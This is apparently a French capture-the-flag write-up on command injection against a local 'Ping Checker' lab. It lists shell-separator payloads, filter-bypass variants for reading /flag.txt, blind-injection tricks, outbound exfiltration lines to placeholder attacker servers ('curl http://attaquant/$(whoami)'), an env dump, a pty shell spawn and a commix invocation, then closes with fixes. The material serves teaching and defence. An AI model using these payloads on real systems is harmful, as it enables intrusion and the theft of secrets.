# Le Page aux Ordres — Injection de Commande

Challenge cible : **http://localhost:5003/** (Ping Checker). Le champ `host` est passé à `ping -c 1 <host>` dans un shell système.

## Résumé

Quand une application construit une commande système en y collant du texte venu de l'utilisateur, les caractères spéciaux du shell (`;`, `&&`, `|`, backticks...) ne sont plus de simples caractères : ils redeviennent de la syntaxe shell. Le serveur croit lancer `ping`, il lance en réalité `ping` PUIS n'importe quelle autre commande que tu as ajoutée, avec les droits du processus serveur.

## Sous-types

### Classique (in-band)
La sortie de la commande injectée est directement renvoyée dans la réponse HTTP — c'est le cas de ce challenge : on voit le résultat de `cat /flag.txt` affiché sur la page.

### Blind
La sortie n'apparaît jamais dans la réponse. On confirme et on exploite via un canal indirect : un délai mesurable (`sleep 5`), ou une requête sortante vers un serveur que l'attaquant contrôle (`curl http://attaquant/$(whoami)`), dont les logs révèlent le résultat.

### Injection d'arguments (argument injection)
Variante plus subtile : l'appli ne passe pas par un shell (`shell=False`), mais construit quand même la LISTE d'arguments d'un binaire à partir d'une entrée non validée. Si l'entrée commence par `-`, elle peut être interprétée comme une option du programme plutôt qu'une valeur (ex: injecter `--output=/etc/cron.d/x` dans un outil qui écrit un fichier), sans jamais casser de syntaxe shell.

```python
subprocess.check_output("ping -c 1 " + host, shell=True)
```

Avec `shell=True` et une concaténation de texte, tout ce que tu mets dans `host` est interprété par le shell. Les séparateurs de commandes shell permettent d'en exécuter une deuxième.

## 1. Séparateurs à tester

```
127.0.0.1; whoami
127.0.0.1 && whoami
127.0.0.1 || whoami
127.0.0.1 | whoami
127.0.0.1 `whoami`
127.0.0.1 $(whoami)
```

```bash
curl -s http://localhost:5003/ --data-urlencode "host=127.0.0.1; whoami" -X POST
```

- `;` exécute la 2e commande quoi qu'il arrive.
- `&&` exécute la 2e seulement si la 1re réussit.
- `||` exécute la 2e seulement si la 1re échoue (utile si le filtrage casse `;`).
- `` ` `` / `$()` : substitution de commande, exécute et insère le résultat.

## 2. Lire le flag

```bash
curl -s http://localhost:5003/ -X POST --data-urlencode "host=127.0.0.1; cat /flag.txt"
```

Si `cat` est filtré, alternatives :

```
127.0.0.1; cat${IFS}/flag.txt         # IFS = separateur de champs, remplace l'espace filtré
127.0.0.1; c''at /flag.txt            # quotes vides qui ne changent rien au sens
127.0.0.1; /bin/cat /flag.txt
127.0.0.1; head /flag.txt
127.0.0.1; more /flag.txt
```

## 3. Injection "blind" (pas de sortie affichée)

Si la sortie n'est pas renvoyée dans la réponse, utiliser :

```
127.0.0.1; sleep 5                 # mesurer le délai -> confirme l'exécution
127.0.0.1; ping -c 3 127.0.0.1     # delai observable
127.0.0.1; curl http://TON_SERVEUR/preuve   # exfiltration via requête sortante (hors-bande)
```

```bash
time curl -s http://localhost:5003/ -X POST --data-urlencode "host=127.0.0.1; sleep 5"
```

## 4. Prise de contrôle plus poussée

```
127.0.0.1; id
127.0.0.1; uname -a
127.0.0.1; ls -la /
127.0.0.1; env                       # peut révéler des secrets en variables d'env
127.0.0.1; python3 -c 'import pty;pty.spawn("/bin/sh")'   # pseudo-shell interactif (si python dispo)
```

## 5. Outils

```bash
# commix : outil dédié à l'injection de commandes
commix --url="http://localhost:5003/" --data="host=127.0.0.1"
```

## Défense

- Ne jamais passer d'entrée utilisateur à un shell — la correction du challenge serait :

```python
# vulnérable : subprocess.check_output("ping -c 1 " + host, shell=True)
subprocess.run(["ping", "-c", "1", host], shell=False, timeout=5)
```

- Une liste d'arguments (`shell=False`) empêche tout caractère spécial shell d'être réinterprété — `host` reste une simple chaîne, jamais de la syntaxe.
- Valider l'entrée avec une liste blanche stricte en plus (ex: regex IP/hostname uniquement) — défense en profondeur, pas un remplacement.
- Si un shell est vraiment inévitable, échapper avec `shlex.quote()` — mais c'est le dernier recours, pas la première ligne de défense.
